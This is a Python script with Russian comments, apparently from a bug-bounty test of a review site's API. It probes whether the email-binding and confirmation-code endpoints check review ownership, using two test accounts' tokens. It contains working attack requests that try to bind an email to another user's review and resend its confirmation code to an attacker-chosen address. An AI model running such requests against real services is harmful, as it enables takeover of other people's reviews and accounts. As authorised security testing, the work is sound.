#!/usr/bin/env python3
# step16_mail_auth.py — Шаг 16.1–16.3: привязка почты к отзыву (GET с побочным эффектом).
#
# ГИПОТЕЗА (из статики шага 16.0):
#   review/add-mail-auth?id=<review_id>&email=<email>&name=<name>
#   review/retry-mail?id=<review_id>&email=<email>
#   review/confirm-mail?id=<review_id>&email=<email>&token=<4 цифры>
#   — все три GET; JWT подставляется автоматически (cf.defaults.headers.common.Authorization).
#   `id` = id ОТЗЫВА из localStorage (myreviews-review-create-review-id), потому что
#   review/create ПУБЛИЧНЫЙ и отзыв не привязан к аккаунту.
#   => на клиенте владельца определить невозможно; ownership либо есть на сервере (по firm_id),
#      либо отсутствует. Проверяем запросом.
#
# КАК ЧИТАТЬ РЕЗУЛЬТАТ (дифференциальный контроль, приём шага 15):
#   403 на чужом отзыве    -> проверка владельца есть (закрыто)
#   400/«неверный код»     -> запрос ДОШЁЛ до бизнес-логики -> ownership НЕ проверяется (кандидат)
#   200 на чужом           -> СТОП, фиксируем эффект
#
# ГЛАВНАЯ ЦЕПОЧКА: retry-mail(id=<чужой отзыв>, email=<моя почта>) — если сервер шлёт код
# на адрес ИЗ ПАРАМЕТРА, а не на сохранённый при add-mail-auth, владелец чужого отзыва
# может быть подменён: код уходит атакующему.
#
# ГРАНИЦЫ: письма только на собственные адреса из .env; изменяющие действия — только на СВОЁМ
# отзыве (13395737, фирма 96978). На отзыв 13403655 (фирма 97071 — моя тестовая, но НЕ
# принадлежит ACC1) — только попытки, которые должны быть отвергнуты.
#
# Usage: python3 _tools/step16_mail_auth.py

import json
import os
import sys
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step16_mail_auth.txt"
PAUSE = 2.0

F_ACC1 = 96978
F_ACC2 = 97071
REVIEW_OWN = 13395737      # свой отзыв ACC1 на своей фирме 96978
REVIEW_FOREIGN = 13403655  # отзыв на 97071 (фирма ACC2) — для ACC1 чужой

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


def mask(m):
    if not m or "@" not in m:
        return "***"
    a, b = m.split("@", 1)
    return f"{a[:2]}***@{b}"


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def jbody(r):
    try:
        return r.json()
    except Exception:
        return None


def brief(r, limit=180):
    j = jbody(r)
    if isinstance(j, dict):
        return (f"{r.status_code} message={str(j.get('message'))[:90]!r} "
                f"data={str(j.get('data'))[:limit]}")
    return f"{r.status_code} {r.text[:limit]!r}"


def pick(j, rid):
    """review/index отдаёт ПЛОСКИЙ список (проверено step16_shape)."""
    if isinstance(j, list):
        for rv in j:
            if isinstance(rv, dict) and rv.get("id") == rid:
                return rv
    return None


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")

    load_env()
    T1 = os.environ.get("MR_ACC1_JWT")
    T2 = os.environ.get("MR_ACC2_JWT")
    E1 = os.environ.get("MR_ACC1_EMAIL")
    E2 = os.environ.get("MR_ACC2_EMAIL")
    if not (T1 and T2 and E1 and E2):
        sys.exit("step16: нет JWT/email в .env")

    log("=== STEP16: привязка почты к отзыву (add-mail-auth / retry-mail / confirm-mail) ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"почты: ACC1={mask(E1)}  ACC2={mask(E2)}")
    log(f"свой отзыв={REVIEW_OWN} (фирма {F_ACC1})   чужой для ACC1={REVIEW_FOREIGN} (фирма {F_ACC2})")
    log("")

    # ------------------------------------------------------------------ B0 baseline
    log("### B0. BASELINE своего отзыва")
    snap_before = None
    r = get(f"review/index?ReviewSearch[firm_id]={F_ACC1}&per-page=50", T1)
    j = jbody(r)
    snap_before = pick(j, REVIEW_OWN)
    log(f"  http={r.status_code} тип={type(j).__name__} найден={bool(snap_before)}")
    if snap_before:
        log(f"  ключи: {sorted(snap_before.keys())}")
        log(f"  снимок: {json.dumps(snap_before, ensure_ascii=False)[:700]}")

    log("")
    log("### B0b. BASELINE отзыва на 97071 (читаю под ACC2 — владелец фирмы)")
    snap_f_before = None
    r = get(f"review/index?ReviewSearch[firm_id]={F_ACC2}&per-page=50", T2)
    j = jbody(r)
    snap_f_before = pick(j, REVIEW_FOREIGN)
    log(f"  http={r.status_code} найден={bool(snap_f_before)}")
    if snap_f_before:
        log(f"  username={snap_f_before.get('username')!r} rating={snap_f_before.get('rating')}")

    res = {}

    # ------------------------------------------------------------------ C1 контроль
    log("")
    log("### C1. КОНТРОЛЬ: add-mail-auth на СВОЁМ отзыве, СВОЯ почта (ACC1)")
    r = get(f"review/add-mail-auth?id={REVIEW_OWN}&email={E1}&name=Mr16", T1)
    res["C1 own add-mail-auth"] = r.status_code
    log("  ->", brief(r, 250))

    log("")
    log("### C2. ЭФФЕКТ контроля")
    r = get(f"review/index?ReviewSearch[firm_id]={F_ACC1}&per-page=50", T1)
    snap_after = pick(jbody(r), REVIEW_OWN)
    if snap_after and snap_before:
        added = sorted(set(snap_after) - set(snap_before))
        removed = sorted(set(snap_before) - set(snap_after))
        changed = {k: (snap_before.get(k), snap_after.get(k))
                   for k in set(snap_before) & set(snap_after)
                   if snap_before.get(k) != snap_after.get(k)}
        log(f"  ключи добавились: {added or 'нет'}   убрались: {removed or 'нет'}")
        log(f"  изменились: {json.dumps(changed, ensure_ascii=False)[:400] if changed else 'нет'}")
        log(f"  снимок: {json.dumps(snap_after, ensure_ascii=False)[:700]}")
    else:
        log("  снимок получить не удалось")

    # ------------------------------------------------------------------ атаки
    log("")
    log(f"### A1. АТАКА: ACC1 -> add-mail-auth на ЧУЖОМ отзыве {REVIEW_FOREIGN}, почта ACC1")
    r = get(f"review/add-mail-auth?id={REVIEW_FOREIGN}&email={E1}&name=Mr16", T1)
    res["A1 foreign add-mail-auth"] = r.status_code
    log("  ->", brief(r, 250))
    a1 = r.status_code == 200

    log("")
    log(f"### A2. ОБРАТНО: ACC2 -> add-mail-auth на МОЁМ отзыве {REVIEW_OWN}, почта ACC2")
    r = get(f"review/add-mail-auth?id={REVIEW_OWN}&email={E2}&name=Mr16", T2)
    res["A2 reverse add-mail-auth"] = r.status_code
    log("  ->", brief(r, 250))

    log("")
    log(f"### A3. БЕЗ JWT: add-mail-auth на чужом отзыве {REVIEW_FOREIGN}")
    r = get(f"review/add-mail-auth?id={REVIEW_FOREIGN}&email={E1}&name=Mr16")
    res["A3 no-jwt add-mail-auth"] = r.status_code
    log("  ->", brief(r, 250))

    log("")
    log("### A4. КОНТРОЛЬ retry-mail: СВОЙ отзыв, СВОЯ почта (ACC1)")
    r = get(f"review/retry-mail?id={REVIEW_OWN}&email={E1}", T1)
    res["A4 own retry-mail"] = r.status_code
    log("  ->", brief(r, 250))

    log("")
    log(f"### A5. АТАКА retry-mail: ЧУЖОЙ отзыв {REVIEW_FOREIGN}, МОЯ почта в параметре (ACC1)")
    log("     (200 => сервер шлёт код на адрес ИЗ ПАРАМЕТРА => цепочка захвата)")
    r = get(f"review/retry-mail?id={REVIEW_FOREIGN}&email={E1}", T1)
    res["A5 foreign retry-mail"] = r.status_code
    log("  ->", brief(r, 250))
    a5 = r.status_code == 200

    log("")
    log(f"### A6. АТАКА confirm-mail: ЧУЖОЙ отзыв {REVIEW_FOREIGN}, неверный код 0000 (ACC1)")
    log("     (400/«неверный код» = дошло до логики; 403 = отсечено по владельцу)")
    r = get(f"review/confirm-mail?id={REVIEW_FOREIGN}&email={E1}&token=0000", T1)
    res["A6 foreign confirm-mail"] = r.status_code
    log("  ->", brief(r, 250))

    log("")
    log("### A7. КОНТРОЛЬ confirm-mail: СВОЙ отзыв, неверный код 0000 (ACC1)")
    r = get(f"review/confirm-mail?id={REVIEW_OWN}&email={E1}&token=0000", T1)
    res["A7 own confirm-mail"] = r.status_code
    log("  ->", brief(r, 250))

    # ------------------------------------------------------------------ эффект
    log("")
    log("### E1. ЭФФЕКТ на чужом отзыве (снимок под ACC2)")
    r = get(f"review/index?ReviewSearch[firm_id]={F_ACC2}&per-page=50", T2)
    now = pick(jbody(r), REVIEW_FOREIGN)
    if now and snap_f_before is not None:
        added = sorted(set(now) - set(snap_f_before))
        changed = {k: (snap_f_before.get(k), now.get(k))
                   for k in set(now) & set(snap_f_before)
                   if snap_f_before.get(k) != now.get(k)}
        log(f"  ключи добавились: {added or 'нет'}")
        log(f"  изменились: {json.dumps(changed, ensure_ascii=False)[:400] if changed else 'нет'}")
        log(f"  снимок: {json.dumps(now, ensure_ascii=False)[:600]}")

    log("")
    log("### ИТОГ (коды)")
    for k, v in res.items():
        log(f"  {k:32s} {v}")
    log("")
    log("### КАК ЧИТАТЬ")
    log("  403 на чужом (A1/A5/A6)     -> ownership проверяется, направление закрыто")
    log("  400/«неверный код» на чужом -> дошло до логики, ownership НЕТ (кандидат)")
    log("  200 на чужом add-mail-auth  -> привязка к чужому отзыву (кандидат)")
    log("  200 на чужом retry-mail     -> код уходит на адрес из параметра (цепочка захвата)")
    _l.close()


if __name__ == "__main__":
    main()
